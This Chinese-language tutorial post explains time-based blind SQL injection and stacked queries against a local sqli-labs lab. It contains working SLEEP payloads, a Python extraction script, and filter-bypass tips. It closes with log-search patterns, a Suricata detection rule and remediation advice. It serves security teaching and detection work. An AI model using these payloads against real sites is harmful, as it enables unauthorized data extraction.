---
id: 1360
title: SQL 注入全解二：时间盲注与堆叠查询的判定流程与利用边界
date: 2026-11-30
tags: [漏洞原理, SQL注入, MySQL, 2026]
status: published
author: K4
cover: null
---

报错注入和布尔盲注能覆盖大部分场景，但有一种情况两者都失效：页面既不回显数据、也不报错，真假条件的响应还完全一样。这时就要靠**时间盲注**——用数据库的响应时延当作"信道"。本篇承接《全解一》，讲清楚时间盲注的判定流程、堆叠查询的边界，以及防守方如何检测。所有操作仅限你自己的靶场或已授权系统。

> 本文为防御/教学导向，所有操作仅限授权靶场或已获授权的系统，用于理解原理与建设检测能力。

## 0x01 前提：搭一个可复现的靶场

```bash
# 授权靶场：sqli-labs（本地 Docker）
docker run -d -p 8080:80 --name sqli-labs acgpiano/sqli-labs
# 访问 http://127.0.0.1:8080，先点 "Setup/reset Database"
curl -s -o /dev/null -w '%{http_code}\n' http://127.0.0.1:8080/
```

时间盲注需要能观察响应耗时，因此建议直接用 `curl` 的 `-w '%{time_total}'` 计时，而不是只看页面内容。

## 0x02 时间盲注的原理

**核心思想**：构造一个 SQL 条件，让它为真时让数据库"睡"一段时间，为假时立即返回。通过测量响应时间，就能把"真/假"这个 1 bit 信息从数据库传到攻击者。

MySQL 常用 `SLEEP()`：

```sql
' AND IF(1=1, SLEEP(5), 0)-- -    条件为真 → 睡 5 秒
' AND IF(1=2, SLEEP(5), 0)-- -    条件为假 → 立即返回
```

用 curl 计时验证：

```bash
BASE="http://127.0.0.1:8080/Less-9/?id="
for cond in "1" "1' and if(1=1,sleep(3),0)-- -" "1' and if(1=2,sleep(3),0)-- -"; do
  t=$(curl -s -o /dev/null -w '%{time_total}' "${BASE}${cond}")
  echo "$cond -> ${t}s"
done
# 预期：第一条 ~0.x 秒；第二条 ~3 秒；第三条 ~0.x 秒
```

**判定流程**：
1. 先测基线响应时间（正常请求）；
2. 发送 `SLEEP(3)` 为真/为假两组请求；
3. 若"为真"那组稳定慢约 3 秒，而"为假"组与基线相当，则确认时间盲注可行；
4. 之后就能用"睡/不睡"替代布尔盲注里的"页面真/假"，逐字符提取数据。

## 0x03 逐字符提取的完整流程

和布尔盲注一样，先求长度、再逐字符猜解，只是把"页面差异"换成"时间差异"。

**① 判断长度**

```bash
# 数据库名长度是否为 8
curl -s -o /dev/null -w '%{time_total}\n' \
  "http://127.0.0.1:8080/Less-9/?id=1' and if(length(database())=8,sleep(3),0)-- -"
# ~3 秒说明长度=8
```

**② 逐字符二分（Python 示例，授权靶场）**

```python
import requests, time

URL = "http://127.0.0.1:8080/Less-9/"
THRESH = 2.0  # 响应超过 2 秒判定为"真"

def blind(cond):
    t0 = time.time()
    requests.get(URL, params={"id": "1' and if(%s,sleep(3),0)-- -" % cond}, timeout=10)
    return (time.time() - t0) >= THRESH

def get_database():
    n = next((i for i in range(1, 50) if blind("length(database())=%d" % i)), 0)
    out = ""
    for pos in range(1, n + 1):
        lo, hi = 32, 126
        while lo < hi:
            mid = (lo + hi) // 2
            if blind("ascii(substr(database(),%d,1))>%d" % (pos, mid)):
                lo = mid + 1
            else:
                hi = mid
        out += chr(lo)
    return out

print("database() =", get_database())
```

运行：

```bash
pip install requests
python3 time_blind.py
# database() = security
```

**关键点**：
- 网络抖动会导致误判，用**多次取样取中位数**比单次判断可靠；
- `THRESH` 要略大于 `SLEEP` 时长的一半，太小会被正常延迟干扰；
- `--batch` 之类的自动化参数在授权测试里也要控制请求频率，避免把靶场打垮。

## 0x04 堆叠查询（Stacked Queries）

**原理**：某些数据库驱动允许一次执行多条以分号分隔的 SQL 语句。如果注入点支持堆叠，攻击者可以在原始查询之后追加第二条语句，例如写入文件、创建用户等——危害通常比盲注更大。

MySQL 是否支持堆叠取决于驱动与调用方式：

| 调用方式 | 是否支持多语句 |
|----------|----------------|
| `mysql_query()` / 多数 ORM 的默认查询 | 通常不支持 |
| `mysqli_multi_query()` | 支持 |
| PDO（未禁用 `MYSQLI_CLIENT_MULTI_STATEMENTS`） | 可能支持 |

**判定方法**（授权靶场）：

```bash
# 通过 SLEEP 观察第二条语句是否被执行
curl -s -o /dev/null -w '%{time_total}\n' \
  "http://127.0.0.1:8080/Less-1/?id=1'; select sleep(3)-- -"
# ~3 秒说明堆叠语句被执行；~0.x 秒说明不支持
```

**利用边界（这是重点）**：
- 堆叠查询能否造成危害，取决于数据库账号权限。应用连接串若用高权限账号，危害会被放大——这正是"最小权限数据库账号"的意义；
- 即便支持堆叠，很多场景仍依赖`FILE`权限、可写目录等条件，不是所有注入都能升级为 RCE；
- **防御视角**：理解边界是为了正确评估风险，而不是为了让利用更顺畅。真正可靠的解法永远是参数化查询。

## 0x05 检测与防御

**防守方如何发现时间盲注？**

时间盲注的流量特征是"同一 URL、参数相近、响应耗时异常且高度规律"。

1. **日志检索**（Nginx）：

```bash
# 找参数里含 sleep/benchmark 的请求
grep -iE 'sleep\(|benchmark\(|pg_sleep|WAITFOR%20DELAY' /var/log/nginx/access.log | head -20

# 按 IP 聚合请求量（盲注会发大量相近请求）
awk '{print $1,$7}' /var/log/nginx/access.log | sed -E 's/id=[0-9]+/id=N/' \
  | sort | uniq -c | sort -rn | head
```

2. **APM / 响应时间监控**：关注同一接口 `P95` 延迟突然升高且伴随大量相似请求——这可能是自动化盲注工具在跑。

3. **Suricata 规则示例**：

```suricata
alert http any any -> any any (msg:"SQLi time-based blind sleep attempt"; \
  http.uri; content:"sleep"; nocase; sid:20261102; rev:1;)
```

4. **根治方案**：
   - 参数化查询 / 预编译语句（唯一可靠方案）；
   - 数据库账号最小权限（限制堆叠查询的危害上限）；
   - 关闭详细错误回显；
   - 对接口做速率限制，增加自动化盲注的成本。

## 0x06 常见坑

1. **网络抖动误判**：公网环境延迟波动大，单次计时不可靠。用中位数 + 多次取样。
2. **SLEEP 被禁用**：部分 WAF/配置会过滤 `sleep()`，可换 `benchmark()`、 heavy query（大表笛卡尔积）等，但原理相同——制造可测的时间差。
3. **堆叠查询误判**：`;` 被过滤或驱动不支持时，追加语句不生效，不要据此判断"无注入"——可能存在其它注入类型。
4. **sqlmap 的时间盲注很慢**：默认每次请求都要等 sleep，全量提取可能耗时很久。授权测试里合理设置 `--time-sec` 与线程数，但别把目标打瘫。
5. **HTTPS 下的日志盲区**：若站点在反向代理后，源 IP 可能是代理地址。需结合 `X-Forwarded-For` 与代理日志还原真实来源。

## 0x07 小结

时间盲注把"响应时延"当成数据回传信道，速度慢但适用面广——当页面既不回显也不报错时，它往往是唯一可行的手工路径。堆叠查询则是另一回事：能否利用取决于驱动与权限，防御上靠"参数化 + 最小权限"双管齐下。理解了信道与边界，检测规则才知道该盯什么：**规律性的高延迟 + 大量相似请求 + 数据库函数关键词**。

## 0x08 参考

- OWASP SQL Injection：https://owasp.org/www-community/attacks/SQL_Injection
- PortSwigger SQL injection 文档：https://portswigger.net/web-security/sql-injection
- sqli-labs：https://github.com/Audi-1/sqli-labs
- sqlmap 文档：https://sqlmap.org/

> 本文用于防御研究、检测工程与安全教学，所有操作仅限授权环境。请勿对未授权系统使用。
